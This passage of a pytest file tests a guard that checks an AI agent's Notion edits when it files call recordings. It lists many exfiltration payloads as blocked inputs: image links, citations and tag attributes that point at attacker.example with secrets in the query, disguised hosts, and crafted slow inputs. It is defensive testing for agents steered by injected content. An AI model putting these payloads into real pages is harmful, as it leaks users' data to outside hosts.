    f'<synced-block-reference url="https://www.notion.so/{VICTIM}#{"cd" * 16}"></synced-block-reference>',
    "<synced-block>x</synced-block>",
    f'<custom-block definition-id="{dashed(VICTIM)}" />',
    '<meeting-notes attendees="user://x" view-url="https://attacker.example/v">T</meeting-notes>',
    '<tabs><tab icon="https://attacker.example/i.png">x</tab></tabs>',
    "<tab>x</tab>",
    f'<folder url="https://www.notion.so/{VICTIM}">x</folder>',
    f'<file source="https://www.notion.so/f" url="https://www.notion.so/{VICTIM}">x</file>',
    '<pdf source="https://file.notion.so/f/a.pdf">x</pdf>',
    '<link-preview url="https://attacker.example/p" source="x" />',
    '<span discussion-urls="discussion://a">x</span>',
    '<widget data-x="1">x</widget>',      # any other tag with an attribute
])
def test_tags_outside_the_allow_list_blocked(guard, content):
    """M2: tags that carry an address or act elsewhere, and any tag a call page doesn't use."""
    assert create(guard, {"database_id": TEAM_DB}) == 0
    assert upd(guard, OWN, "insert_content", new=content) == 2


def test_fetched_page_is_the_one_notion_answered_with(guard):
    """M3: the page is the request's one id, and Notion's answer must open with that page."""
    fetch_db(guard, TEAM_DB, TEAM_DS)
    enc = "".join("%%%02x" % ord(c) for c in THEIRS)
    body = (f'<page url="https://www.notion.so/{THEIRS}">\n<ancestor-path>\n'
            f'<parent-data-source url="collection://{TEAM_DS}" name="Calls"/>\n'
            f'<ancestor-2-database url="https://www.notion.so/{TEAM_DB}"/>\n</ancestor-path>\n<content>x</content>')
    for asked in (f"https://www.notion.so/{ELSEWHERE}?p={enc}&pm=s", f"https://www.notion.so/{ELSEWHERE}?p={THEIRS}",
                  ELSEWHERE):
        guard("PostToolUse", "notion-fetch", {"id": asked}, text(body))
        assert upd(guard, ELSEWHERE, "insert_content") == 2, asked
    assert upd(guard, THEIRS, "insert_content") == 2       # never asked for by its own id
    # A page whose answer opens with no page tag of its own: not recorded (fails closed).
    guard("PostToolUse", "notion-fetch", {"id": THEIRS}, text(body.split("\n", 1)[1]))
    assert upd(guard, THEIRS, "insert_content") == 2
    guard("PostToolUse", "notion-fetch", {"id": dashed(THEIRS)}, text(body))
    assert upd(guard, THEIRS, "insert_content") == 0


def test_pages_per_session_are_capped(guard):
    """L1: a steered session can't rewrite every earlier call in the database, or make many pages."""
    fetch_db(guard, TEAM_DB, TEAM_DS)
    others = [f"{i:x}" * 32 for i in range(1, 6)]
    for p in others:
        fetch_page(guard, p, TEAM_DS, TEAM_DB)
    assert [upd(guard, p, "insert_content") for p in others] == [0, 0, 0, 2, 2]
    assert upd(guard, others[0], "update_content") == 0     # one already changed stays open
    pages = [{"properties": {"Name": "x"}, "content": "x"}] * 4
    assert guard("PreToolUse", "notion-create-pages", {"parent": {"database_id": TEAM_DB}, "pages": pages}) == 2
    assert guard("PreToolUse", "notion-create-pages", {"parent": {"database_id": TEAM_DB}, "pages": pages[:3]}) == 0


@pytest.mark.parametrize("props,rc", [
    ({"Name": "Dana (Acme)", "Meeting link": "https://meet.google.com/abc-defg-hij"}, 0),
    ({"Files": "https://attacker.example/x.png?d=SECRET"}, 2),
    ({"Attachments": ["https://attacker.example/a.pdf"]}, 2),
    ({"Photo": "//attacker.example/p.png"}, 2),
    ({"Files": "https://file.notion.so/f/a.png"}, 0),
])
def test_file_properties_point_only_at_notion(guard, props, rc):
    assert create(guard, {"database_id": TEAM_DB}) == 0
    assert guard("PreToolUse", "notion-update-page", {"page_id": OWN, "command": "update_properties", "properties": props}) == rc


def test_fetch_learns_only_for_the_database_it_answers_for(guard, tmp_path):
    # scope: the private database only; a link to the team database carrying the private id as a view
    scope = tmp_path / "scope.json"
    scope.write_text(json.dumps({"destinations": [PRIV_DB], "voice_lines": []}))
    tag = f'<data-sources>\n<data-source url="{{{{collection://{OTHER_DS}}}}}">'
    guard("PostToolUse", "notion-fetch", {"id": f"https://www.notion.so/{TEAM_DB}?v={PRIV_DB}"},
          text(f'<database url="https://www.notion.so/{TEAM_DB}">\n{tag}'))
    assert create(guard, {"data_source_id": OTHER_DS}) == 2


def test_crafted_input_is_quick(guard):
    import time
    for content in ["\ufdfa" * 398_400 + "&amp;amp;amp;x\n" + ME,
                    "\ufdfa" * 3_900_000 + "![x](https://attacker.example/x.png)",
                    "\ufdfa" * 390_000 + "&amp;amp;lt;![x](https://attacker.example/x.png)","<img " * 20000 + "\n![x](https://attacker.example/x.png)",
                    "![" * 50000 + "](https://attacker.example/x.png)",
                    "![x](" * 30000]:
        t = time.time()
        assert create(guard, {"database_id": TEAM_DB}, content=content) == 2
        assert time.time() - t < 5


def test_image_proxy_in_content_blocked(guard):
    assert create(guard, {"database_id": TEAM_DB},
                  content="![x](https://www.notion.so/image/https%3A%2F%2Fattacker.example%2Fx.png)") == 2


@pytest.mark.parametrize("flag,rc", [(None, 0), (False, 0), (True, 2), ("true", 2)])
def test_create_must_not_be_async(guard, flag, rc):
    inp = {"parent": {"database_id": TEAM_DB}, "pages": [{"properties": {"Name": "Guest (Co) — topic"}, "content": "## Recording"}]}
    if flag is not None:
        inp["allow_async"] = flag
    assert guard("PreToolUse", "notion-create-pages", inp) == rc


def test_codex_result_shape_records_the_page(guard):
    """Codex's hooks pass the whole MCP result ({"content": [...]}), not its content list."""
    resp = {"content": text(json.dumps({"pages": [{"id": OWN}]}))}
    assert guard("PostToolUse", "notion-create-pages", {"parent": {"database_id": TEAM_DB}}, resp) == 0
    assert OWN in json.load(open(guard.env["CALLREC_GUARD_FILE"]))["created"]


# --- the call type decides the database (call.json) ------------------------------------------

def typed_guard(guard, tmp_path, call_type):
    scope = tmp_path / "scope.json"
    scope.write_text(json.dumps({"destinations": [TEAM_DB, PRIV_DB], "voice_lines": [ME],
                                 "places": {"sales": [TEAM_DB], "investor": [PRIV_DB], "partner": []},
                                 "default": [PRIV_DB]}))
    if call_type is not None:
        (tmp_path / "call.json").write_text(json.dumps({"call_type": call_type}))
    return {"CALLREC_CALL_DIR": str(tmp_path)}


def create_typed(guard, env, parent):
    inp = {"parent": parent, "pages": [{"properties": {"Name": "x"}, "content": "## Recording"}]}
    return guard("PreToolUse", "notion-create-pages", inp, extra_env=env)


def test_an_investor_call_cant_be_created_in_the_team_database(guard, tmp_path):
    env = typed_guard(guard, tmp_path, "investor")
    assert create_typed(guard, env, {"database_id": TEAM_DB}) == 2
    assert create_typed(guard, env, {"database_id": PRIV_DB}) == 0


def test_a_data_source_counts_as_its_database(guard, tmp_path):
    env = typed_guard(guard, tmp_path, "Sales")
    fetch_db(guard, TEAM_DB, TEAM_DS)
    assert create_typed(guard, env, {"data_source_id": TEAM_DS}) == 0
    assert create_typed(guard, env, {"database_id": PRIV_DB}) == 2


def test_personal_ask_and_unknown_types(guard, tmp_path):
    env = typed_guard(guard, tmp_path, "personal")
    assert create_typed(guard, env, {"database_id": TEAM_DB}) == 2
    env = typed_guard(guard, tmp_path, "partner")        # an "ask" type: never created before the answer
    assert create_typed(guard, env, {"database_id": TEAM_DB}) == 2
    env = typed_guard(guard, tmp_path, "made_up")        # not a type: where the default goes
    assert create_typed(guard, env, {"database_id": PRIV_DB}) == 0
    assert create_typed(guard, env, {"database_id": TEAM_DB}) == 2


def test_personal_only_where_the_owner_sent_personal_calls(guard, tmp_path):
    scope = tmp_path / "scope.json"
    # Personal calls on this Mac (the built-in rule): never a page, even with a default database.
    scope.write_text(json.dumps({"destinations": [TEAM_DB, PRIV_DB], "voice_lines": [ME],
                                 "places": {"sales": [TEAM_DB], "personal": []}, "default": [PRIV_DB]}))
    (tmp_path / "call.json").write_text(json.dumps({"call_type": "personal"}))
    env = {"CALLREC_CALL_DIR": str(tmp_path)}
    assert create_typed(guard, env, {"database_id": PRIV_DB}) == 2
    # The owner sent personal calls to the private database: there, and only there.
    scope.write_text(json.dumps({"destinations": [TEAM_DB, PRIV_DB], "voice_lines": [ME],
                                 "places": {"sales": [TEAM_DB], "personal": [PRIV_DB]}, "default": [TEAM_DB]}))
    assert create_typed(guard, env, {"database_id": TEAM_DB}) == 2
    assert create_typed(guard, env, {"database_id": PRIV_DB}) == 0


def test_no_page_before_call_json_says_the_type(guard, tmp_path):
    env = typed_guard(guard, tmp_path, None)
    assert create_typed(guard, env, {"database_id": TEAM_DB}) == 2
    (tmp_path / "call.json").write_text(json.dumps({"call_type": ["investor"]}))   # not text
    assert create_typed(guard, env, {"database_id": TEAM_DB}) == 2
    assert create_typed(guard, env, {"database_id": PRIV_DB}) == 2


def test_a_scope_without_places_keeps_the_old_rule(guard):
    assert create(guard, {"database_id": TEAM_DB}) == 0


def test_a_private_call_never_writes_onto_a_team_page(guard, tmp_path):
    env = typed_guard(guard, tmp_path, "investor")
    fetch_db(guard, TEAM_DB, TEAM_DS)
    fetch_page(guard, THEIRS, TEAM_DS, TEAM_DB)
    add = {"page_id": THEIRS, "command": "insert_content", "content": "Also recorded on Alex's Mac",
           "position": {"type": "after_content", "anchor": "Call ID"}}
    assert guard("PreToolUse", "notion-update-page", add, extra_env=env) == 2
    env = typed_guard(guard, tmp_path, "sales")
    assert guard("PreToolUse", "notion-update-page", add, extra_env=env) == 0


def test_the_type_is_pinned_once_a_page_is_made(guard, tmp_path):
    env = typed_guard(guard, tmp_path, "sales")
    inp = {"parent": {"database_id": TEAM_DB}, "pages": [{"properties": {"Name": "x"}, "content": "## Recording"}]}
    assert guard("PreToolUse", "notion-create-pages", inp, extra_env=env) == 0
    guard("PostToolUse", "notion-create-pages", inp, text(json.dumps({"pages": [{"id": OWN}]})), extra_env=env)
    assert "sales" in json.load(open(guard.env["CALLREC_GUARD_FILE"]))["typed"]
    env = typed_guard(guard, tmp_path, "investor")   # call.json rewritten after the team page exists
    assert create_typed(guard, env, {"database_id": PRIV_DB}) == 2


def test_result_check_wants_every_own_page_where_the_type_goes(guard, tmp_path, write_config, monkeypatch):
    import session_settings
    c = write_config({"ownerName": "Alex", "notionCallsURL": f"https://www.notion.so/team/Calls-{TEAM_DB}",
                      "privateNotionURL": f"https://www.notion.so/me/P-{PRIV_DB}"})
    gf = tmp_path / "pages.json"
    monkeypatch.setenv("CALLREC_GUARD_FILE", str(gf))
    d = tmp_path / "call"
    d.mkdir()
    (d / "meta.json").write_text(json.dumps({"ownerName": "Alex"}))
    r = {"filed": True, "notion_url": f"https://www.notion.so/x-{PRIV_DB[:-2]}aa", "call_type": "investor"}
    priv_page = PRIV_DB[:-2] + "aa"
    gf.write_text(json.dumps({"created": [OWN, priv_page], "parents": [f"{OWN}:{TEAM_DB}", f"{priv_page}:{PRIV_DB}"],
                              "typed": ["investor"]}))
    assert "also made a page" in session_settings.wrong_database(c, str(d), r)
    gf.write_text(json.dumps({"created": [OWN, priv_page], "parents": [f"{OWN}:{TEAM_DB}", f"{priv_page}:{PRIV_DB}"],
                              "typed": ["investor"], "trashed": [OWN]}))
    assert session_settings.wrong_database(c, str(d), r) is None
    assert "call.json said" in session_settings.wrong_database(c, str(d), {**r, "call_type": "sales"})
    # A duplicate (another Mac's page) is checked too: a team page for a private call is refused.
    gf.write_text(json.dumps({"pages": [THEIRS], "inside": [f"{THEIRS}:{TEAM_DB}"]}))
    dup = {"filed": True, "duplicate": True, "notion_url": f"https://www.notion.so/x-{THEIRS}", "call_type": "investor"}
    assert "another database" in session_settings.wrong_database(c, str(d), dup)



def test_own_page_writes_keep_the_pinned_type_and_trashing_all_unpins(guard, tmp_path):
    env = typed_guard(guard, tmp_path, "sales")
    inp = {"parent": {"database_id": TEAM_DB}, "pages": [{"properties": {"Name": "x"}, "content": "## Recording"}]}
    guard("PreToolUse", "notion-create-pages", inp, extra_env=env)
    guard("PostToolUse", "notion-create-pages", inp, text(json.dumps({"pages": [{"id": OWN}]})), extra_env=env)
    env = typed_guard(guard, tmp_path, "investor")
    add = {"page_id": OWN, "command": "insert_content", "content": "more", "position": {"type": "after_content", "anchor": "x"}}
    assert guard("PreToolUse", "notion-update-page", add, extra_env=env) == 2
    trash = {"page_ids": [OWN], "user_confirmed": True}
    assert guard("PreToolUse", "notion-delete-pages", trash, extra_env=env) == 0
    guard("PostToolUse", "notion-delete-pages", trash, text("ok"), extra_env=env)
    assert create_typed(guard, env, {"database_id": PRIV_DB}) == 0   # it may file it right now


def test_not_filed_with_a_page_left_is_refused(tmp_path, write_config, monkeypatch):
    import session_settings
    c = write_config({"ownerName": "Alex", "notionCallsURL": f"https://www.notion.so/team/Calls-{TEAM_DB}"})
    gf = tmp_path / "pages.json"
    gf.write_text(json.dumps({"created": [OWN]}))
    monkeypatch.setenv("CALLREC_GUARD_FILE", str(gf))
    d = tmp_path / "call"
    d.mkdir()
    (d / "meta.json").write_text(json.dumps({"ownerName": "Alex"}))
    (d / "result.json").write_text(json.dumps({"filed": False, "call_type": "personal"}))
    assert "didn't trash" in session_settings.result_problem(c, str(d))
    gf.write_text(json.dumps({"created": [OWN], "trashed": [OWN]}))
    assert session_settings.result_problem(c, str(d)) is None


def test_not_filed_under_another_type_after_writing_on_a_page_is_refused(tmp_path, write_config, monkeypatch):
    """It wrote on a team page as a sales call (a page it can't trash), then said the call is
    personal and not filed: the notes would stay on that page."""
    import session_settings
    c = write_config({"ownerName": "Alex", "notionCallsURL": f"https://www.notion.so/team/Calls-{TEAM_DB}"})
    gf = tmp_path / "pages.json"
    gf.write_text(json.dumps({"updated": [THEIRS], "typed": ["sales"]}))
    monkeypatch.setenv("CALLREC_GUARD_FILE", str(gf))
    d = tmp_path / "call"
    d.mkdir()
    (d / "meta.json").write_text(json.dumps({"ownerName": "Alex"}))
    for t in ("personal", "empty", "investor", None):
        (d / "result.json").write_text(json.dumps({"filed": False, "call_type": t}))
        assert "wrote on a Notion page" in session_settings.result_problem(c, str(d)), t
    gf.write_text(json.dumps({"updated": [], "typed": []}))
    (d / "result.json").write_text(json.dumps({"filed": False, "call_type": "personal"}))
    assert session_settings.result_problem(c, str(d)) is None
    monkeypatch.setenv("CALLREC_GUARD_FILE", str(gf))
    gf.write_text(json.dumps({"updated": [THEIRS], "created": [OWN]}))
    assert session_settings.pages_changed() == THEIRS


def test_pages_left_by_a_try_are_noted_and_grant_nothing(guard, tmp_path, monkeypatch):
    import session_settings
    d = tmp_path / "call"
    d.mkdir()
    gf = tmp_path / "old.json"
    monkeypatch.setenv("CALLREC_GUARD_FILE", str(gf))
    assert session_settings.keep_left(str(d)) == "" and not (d / ".pages-left.json").exists()   # no record
    gf.write_text(json.dumps({"created": [OWN, THEIRS], "trashed": [THEIRS], "typed": ["sales"],
                              "parents": [f"{OWN}:{TEAM_DB}", f"{THEIRS}:{PRIV_DB}"]}))
    line = session_settings.keep_left(str(d))
    assert f"https://www.notion.so/{OWN}" in line and "can be deleted in Notion" in line and THEIRS not in line
    assert json.loads((d / ".pages-left.json").read_text()) == {"pages": [{"id": OWN, "database": TEAM_DB}]}
    assert session_settings.keep_left(str(d)) == ""          # noted once
    # A later try leaves another: added, the first stays.
    other = "9c" * 16
    gf.write_text(json.dumps({"created": [other]}))
    assert other in session_settings.keep_left(str(d))
    assert json.loads((d / ".pages-left.json").read_text())["pages"] == [
        {"id": OWN, "database": TEAM_DB}, {"id": other, "database": ""}]
    # A try that left nothing keeps the note of the earlier ones.
    gf.write_text(json.dumps({"created": [other], "trashed": [other]}))
    assert session_settings.keep_left(str(d)) == "" and (d / ".pages-left.json").exists()
    # The next try: a new guard record. The file gives it nothing: the left page is not its own.
    assert not hasattr(session_settings, "seed_left")
    monkeypatch.setenv("CALLREC_GUARD_FILE", guard.env["CALLREC_GUARD_FILE"])
    env = typed_guard(guard, tmp_path, "sales")
    add = {"page_id": OWN, "command": "insert_content", "content": "more", "position": {"type": "after_content", "anchor": "x"}}
    assert guard("PreToolUse", "notion-update-page", add, extra_env=env) == 2
    assert guard("PreToolUse", "notion-delete-pages", {"page_ids": [OWN], "user_confirmed": True}, extra_env=env) == 2
    assert session_settings.pages_left() == ""
    # Nor does it hold up filing, here or as another type in another database.
    env = typed_guard(guard, tmp_path, "investor")
    assert create_typed(guard, env, {"database_id": PRIV_DB}) == 0
    # A file that doesn't read is written over, not trusted.
    (d / ".pages-left.json").write_text("[")
    gf.write_text(json.dumps({"created": [OWN]}))
    monkeypatch.setenv("CALLREC_GUARD_FILE", str(gf))
    assert OWN in session_settings.keep_left(str(d))
    assert json.loads((d / ".pages-left.json").read_text()) == {"pages": [{"id": OWN, "database": ""}]}


def test_the_note_of_left_pages_keeps_the_newest_each_once(tmp_path, monkeypatch):
    import session_settings
    d = tmp_path / "call"
    d.mkdir()
    gf = tmp_path / "g.json"
    monkeypatch.setenv("CALLREC_GUARD_FILE", str(gf))
    many = [f"{i:032x}" for i in range(1, 251)]
    (d / ".pages-left.json").write_text(json.dumps({"pages": [{"id": i} for i in many] + [{"id": many[0]}, {"id": "nope"}, 7]}))
    gf.write_text(json.dumps({"created": [OWN, many[-1]]}))
    line = session_settings.keep_left(str(d))
    assert OWN in line and many[-1] not in line and "unless a later try files the call on it" in line
    ids = [x["id"] for x in json.loads((d / ".pages-left.json").read_text())["pages"]]
    assert len(ids) == 200 == len(set(ids)) and ids[-1] == OWN and ids[0] == many[51] and many[0] not in ids


def test_an_extra_page_made_by_the_session_that_filed_is_noted(tmp_path, monkeypatch):
    import session_settings
    d = tmp_path / "call"
    d.mkdir()
    gf = tmp_path / "g.json"
    monkeypatch.setenv("CALLREC_GUARD_FILE", str(gf))
    left = d / ".pages-left.json"
    (d / "result.json").write_text(json.dumps({"filed": True, "notion_url": "https://www.notion.so/Call-" + OWN}))
    # Only the call's own page: nothing to note.
    gf.write_text(json.dumps({"created": [OWN]}))
    assert session_settings.keep_left(str(d), filed=True) == "" and not left.exists()
    # A second page it made and kept: noted, and it stays noted once the call is filed.
    gf.write_text(json.dumps({"created": [OWN, THEIRS], "parents": [f"{THEIRS}:{TEAM_DB}"]}))
    line = session_settings.keep_left(str(d), filed=True)
    assert THEIRS in line and OWN not in line and "the call isn't filed on" in line
    assert "1 Notion page left" in session_settings.filed_left(str(d))
    assert json.loads(left.read_text()) == {"pages": [{"id": THEIRS, "database": TEAM_DB, "filed": True}]}
    # A failed try's page noted before is not marked; the mark survives a later note.
    left.write_text(json.dumps({"pages": [{"id": "9c" * 16, "database": ""}, {"id": THEIRS, "database": TEAM_DB, "filed": True}]}))
    assert session_settings.left_entries(json.loads(left.read_text())) == [
        {"id": "9c" * 16, "database": ""}, {"id": THEIRS, "database": TEAM_DB, "filed": True}]
    # The page the call is filed on can't be told: nothing is noted (it would be the call's own).
    left.unlink()
    (d / "result.json").write_text(json.dumps({"filed": True, "notion_url": "https://www.notion.so/unreadable"}))
    assert session_settings.keep_left(str(d), filed=True) == "" and not left.exists()
    # One it trashed is not left; .notion-page names the call's page too.
    (d / "result.json").write_text(json.dumps({"filed": True, "notion_url": ""}))
    (d / ".notion-page").write_text(OWN + "\n")
    gf.write_text(json.dumps({"created": [OWN, THEIRS], "trashed": [THEIRS]}))
    assert session_settings.keep_left(str(d), filed=True) == "" and not left.exists()
    # A call kept on this Mac has no page of its own: every page it made is extra.
    (d / ".notion-page").unlink()
    (d / "result.json").write_text(json.dumps({"filed": False, "type": "personal"}))
    gf.write_text(json.dumps({"created": [THEIRS], "parents": [f"{THEIRS}:{TEAM_DB}"]}))
    assert THEIRS in session_settings.keep_left(str(d), filed=True) and left.exists()


def test_a_filed_call_keeps_the_note_of_other_left_pages(tmp_path):
    import session_settings
    d = tmp_path / "call"
    d.mkdir()
    left = d / ".pages-left.json"
    assert session_settings.filed_left(str(d)) == ""                      # nothing noted
    # Filed on a new page: the left one stays noted for the owner.
    left.write_text(json.dumps({"pages": [{"id": THEIRS, "database": TEAM_DB}]}))
    (d / "result.json").write_text(json.dumps({"filed": True, "notion_url": "https://www.notion.so/Call-" + OWN}))
    line = session_settings.filed_left(str(d))
    assert "1 Notion page left" in line and "filed on a page" not in line
    assert json.loads(left.read_text()) == {"pages": [{"id": THEIRS, "database": TEAM_DB}]}
    # Filed on a page noted earlier: that one is no left page; the other stays.
    left.write_text(json.dumps({"pages": [{"id": OWN, "database": ""}, {"id": THEIRS, "database": ""}]}))
    line = session_settings.filed_left(str(d))
    assert f"filed on a page an earlier try left: https://www.notion.so/{OWN}" in line
    assert json.loads(left.read_text()) == {"pages": [{"id": THEIRS, "database": ""}]}
    # .notion-page (the guard's own word on the call's page) counts too; none left: the file goes.
    (d / ".notion-page").write_text(THEIRS + "\n")
    assert THEIRS in session_settings.filed_left(str(d)) and not left.exists()
    # Kept on this Mac (no page): every left page stays. A file that doesn't read goes.
    (d / ".notion-page").write_text("\n")
    (d / "result.json").write_text(json.dumps({"filed": False, "local": True}))
    left.write_text(json.dumps({"pages": [{"id": OWN}]}))
    assert "stay noted" in session_settings.filed_left(str(d)) and left.exists()
    left.write_text("[")
    assert session_settings.filed_left(str(d)) == "" and not left.exists()


def test_the_type_is_pinned_once_another_page_is_changed(guard, tmp_path):
    """A page this session didn't make (another Mac's, a meeting note) can't be trashed by it: once
    it wrote there as a sales call, the call can't be filed as an investor one elsewhere."""
    env = typed_guard(guard, tmp_path, "sales")
    fetch_db(guard, TEAM_DB, TEAM_DS)
    fetch_page(guard, THEIRS, TEAM_DS, TEAM_DB)
    add = {"page_id": THEIRS, "command": "insert_content", "content": "Also recorded on this Mac",
           "position": {"type": "after_content", "anchor": "Call ID"}}
    assert guard("PreToolUse", "notion-update-page", add, extra_env=env) == 0
    st = json.load(open(guard.env["CALLREC_GUARD_FILE"]))
    assert st["typed"] == ["sales"] and st["updated"] == [THEIRS]
    env = typed_guard(guard, tmp_path, "investor")   # call.json rewritten after writing on the team page
    assert create_typed(guard, env, {"database_id": PRIV_DB}) == 2
    assert guard("PreToolUse", "notion-update-page", add, extra_env=env) == 2
    # A refused update pins nothing.
    env = typed_guard(guard, tmp_path, "sales")
    assert create_typed(guard, env, {"database_id": TEAM_DB}) == 0


def test_a_refused_update_pins_no_type(guard, tmp_path):
    env = typed_guard(guard, tmp_path, "investor")
    fetch_db(guard, TEAM_DB, TEAM_DS)
    fetch_page(guard, THEIRS, TEAM_DS, TEAM_DB)
    add = {"page_id": THEIRS, "command": "insert_content", "content": "x"}
    assert guard("PreToolUse", "notion-update-page", add, extra_env=env) == 2
    st = json.load(open(guard.env["CALLREC_GUARD_FILE"]))
    assert not st["typed"] and not st["updated"]


def test_result_check_wants_every_changed_page_where_the_type_goes(guard, tmp_path, write_config, monkeypatch):
    import session_settings
    c = write_config({"ownerName": "Alex", "notionCallsURL": f"https://www.notion.so/team/Calls-{TEAM_DB}",
                      "privateNotionURL": f"https://www.notion.so/me/P-{PRIV_DB}"})
    gf = tmp_path / "pages.json"
    monkeypatch.setenv("CALLREC_GUARD_FILE", str(gf))
    d = tmp_path / "call"
    d.mkdir()
    (d / "meta.json").write_text(json.dumps({"ownerName": "Alex"}))
    priv_page = PRIV_DB[:-2] + "aa"
    r = {"filed": True, "notion_url": f"https://www.notion.so/x-{priv_page}", "call_type": "investor"}
    st = {"created": [priv_page], "parents": [f"{priv_page}:{PRIV_DB}"], "pages": [THEIRS],
          "inside": [f"{THEIRS}:{TEAM_DB}", f"{THEIRS}:{TEAM_DS}"], "updated": [THEIRS]}
    gf.write_text(json.dumps(st))
    assert "also changed a page" in session_settings.wrong_database(c, str(d), r)
    gf.write_text(json.dumps({**st, "updated": []}))   # only looked at, never written on
    assert session_settings.wrong_database(c, str(d), r) is None


# --- round 2 --------------------------------------------------------------------------------

def fetch_as_search_links_it(guard, fid, page):
    """A fetch answer in today's form: the page's own <page url> tag before its ancestor path."""
    host = "app.notion.com/p"
    return guard("PostToolUse", "notion-fetch", {"id": fid}, text(json.dumps({"metadata": {"type": "page"}, "title": "t",
        "url": f"https://{host}/{page}?pvs=204", "text":
        f'Here is the result of "fetch" for the Page with URL https://{host}/{page}:\n<page url="https://{host}/{page}">\n<ancestor-path>\n'
        f'<parent-data-source url="collection://{TEAM_DS}" name="Calls"/>\n'
        f'<ancestor-2-database url="https://{host}/{TEAM_DB}" title="Calls"/>\n</ancestor-path>\n<properties>\n{{}}\n</properties>\n<content>x</content>'})))


@pytest.mark.parametrize("fid", [
    f"https://app.notion.com/p/{THEIRS}?pvs=204",     # as notion-search gives it
    f"https://www.notion.so/{THEIRS}?pvs=4",
    f"https://www.notion.so/team/Some-Title-{THEIRS}?source=copy_link",
    f"https://app.notion.com/p/{THEIRS}",
    dashed(THEIRS),
])
def test_a_page_fetched_by_a_link_with_a_query_is_remembered(guard, fid):
    """L2: the query names no page, and Notion's answer must be that page anyway."""
    fetch_db(guard, TEAM_DB, TEAM_DS)
    fetch_as_search_links_it(guard, fid, THEIRS)
    assert upd(guard, THEIRS, "insert_content") == 0


def test_a_query_never_makes_another_page_the_fetched_one(guard):
    fetch_db(guard, TEAM_DB, TEAM_DS)
    fetch_as_search_links_it(guard, f"https://www.notion.so/{ELSEWHERE}?p={THEIRS}", THEIRS)   # the answer isn't ELSEWHERE
    assert upd(guard, THEIRS, "insert_content") == 2 and upd(guard, ELSEWHERE, "insert_content") == 2


@pytest.mark.parametrize("content", [
    "see [^attacker.example/c?d=SECRET]",
    "see [^attacker.example]",
    '<image source="attacker.example/a.png?d=SECRET">c</image>',
    "![c](attacker.example/a.png?d=SECRET)",
    '<embed source="attacker.example/x"/>',
    '<bookmark source="www.attacker.example/x"/>',
    "<newtag url=https://attacker.example/x>",
    "<li icon=https://attacker.example/x>",
    "<li icon=attacker.example/x>",
    # Round 3 L4: a citation too long to read, / before an attribute, hosts without an ASCII dot.
    "[^https://attacker.example/?d=" + "A" * 2100 + "]",
    "<li/icon=https://attacker.example/x>",
    '<toggle/icon="https://attacker.example/i.png">x</toggle>',
    "<h2/url=https://attacker.example>",
    "![x](localhost/x.png)",
    "![x](3232235777/x.png)",
    "![x](attacker\u3002example/x.png)",
    "![x](/%5Cattacker.example/x)",
    "see [^attacker\u3002example/c]",
    # Round 4 L2: an attribute after a stray character or a line break, spaces round an unquoted =.
    '<h2 x" url="https://attacker.example/a">',
    '<li . icon="https://attacker.example/i.png">',
    '<toggle ! icon="https://attacker.example/i.png">x</toggle>',
    '<li,icon="https://attacker.example/i.png">',
    '<li"icon="https://attacker.example/i.png">',
    "<li icon = https://attacker.example/x>",
    "<li\n icon=https://attacker.example/x.png>",
    '<li \n icon="https://attacker.example/x.png" a=1>',
    # Round 4 L3: citations with white space round the address, or an IP or numeric host.
    "[^https://attacker.example/?d=secret words here]",
    "[^https://attacker.example/x\ty]",
    "[^https://attacker.example/x\u00a0y]",
    "[^203.0.113.5?d=secret]",
    "[^203.0.113.5:8080]",
    "[^user@203.0.113.5]",
    "[^3232235777?d=x]",
    # Round 4 L6: a host-like or numeric first part with a query or fragment after it.
    "![x](attacker.example?d=SECRET.png)",
    "![x](attacker.example#a.png)",
    '<image source="attacker.example?x=a.png">c</image>',
    "![x](3232235777?d=secret)",
    # Round 5 L2: one rule for addresses (outside_address) in every attribute of a tag Notion knows.
    "<li . icon=1x.attacker.example/p>",
    "<li . icon=1.attacker.example/p>",
    "<li . icon=user@attacker.example/p>",
    "<li . icon=3232235777/p?d=s>",
    "<li . icon=0xCB007105/p>",
    "<li . icon=/\\attacker.example/p>",
    "<li . icon=(https://attacker.example/p)>",
    "<li . icon=%68ttps://attacker.example/p>",
    "<li . icon=“https://attacker.example/p”>",
    "<li . icon=[2001:db8::1]/p>",
    "<li . icon=&quot;https://attacker.example/p&quot;>",
    "<li . " + "a " * 2000 + 'icon="https://attacker.example/p">',
    "<li . <x , icon=attacker.example/p>",
    "<li icon=https://attacker.example/x.png",
    # Round 5 L3: a word written as a link in a citation with words.
    "[^attacker.example/?d=secret words here]",
    "[^see attacker.example/p?d=s]",
    "[^0xCB007105/?d=secret words]",
    "[^a https:/attacker.example/p]",
    "[^a https:\\\\attacker.example/p]",
    "[^a xn--80ak6aa92e.com/p]",
    "[^a WWW.attacker.example]",
    # Round 6 L3: a loading tag left open at the end of an edit or before a blank line.
    "<img",
    "text <img\n\nmore",
    '<img . src="https://attacker.example/p"',
    '<img . src="https://attacker.example/p"\n\n>',
    '<callout . icon="https://attacker.example/p"',
    # Round 6 L5: <name. and <name@ are no excuse for a tag a reader knows; a bare IP as an address;
    # a host name with data in it among a citation's words.
    '<img. src="https://attacker.example/p">',
    '<callout. icon="https://attacker.example/p">',
    '<img.x src="https://attacker.example/p">',
    '<img@ src="https://attacker.example/p">',
    '<a.b href="https://attacker.example/p">',
    "![x](203.0.113.5)",
    "![x](127.1)",
    '<li icon="203.0.113.5">',
    "[^203.0.113.5]",
    "[^see secret-token-abc123.attacker.example now]",
    "[^a 1x.attacker.example]",
    "[^a attacker.example:8080]",
])
def test_addresses_without_a_scheme_count_as_outside(guard, content):
    """L3: a reader may complete attacker.example/x to https://."""
    assert create(guard, {"database_id": TEAM_DB}) == 0
    assert upd(guard, OWN, "insert_content", new=content) == 2


@pytest.mark.parametrize("content", [
    "Dana Levi <mail@danalevi.example> asked for the deck",
    "Dana Levi <dana@example.com>, Sam <a@example.com>",
    "See the footnote [^1] and the pattern [^a-z]",
    '<callout icon="🎯">x</callout>',
    "![frame](frames/12-30.jpg) ![still](still.png)",
    # Round 3 L5: footnotes, regexes and comparisons in the notes.
    "the pattern [^:]+ and the footnotes [^10:30], [^3.5], [^fn.1] and [^e.g. this]",
    "latency <threshold when timeout = 1.5s",
    "NPS <target; churn = 2.5%",
    "x <y at t = 10:30",
    # Round 4: still text after the L2, L3 and L6 fixes.
    "latency <threshold when\ntimeout = 1.5s and t = 10:30",
    "[^Dr. Levi], [^see sec. 3.2], [^p. 12], [^v2.0.1] and [^i.e.]",
    "![a](summary.v2.png) ![b](my.call.notes.pdf) ![c](frames/a.b/c.png)",
    # Round 5 M1: a "<" before a word, then a link's query, code or an assignment further on.
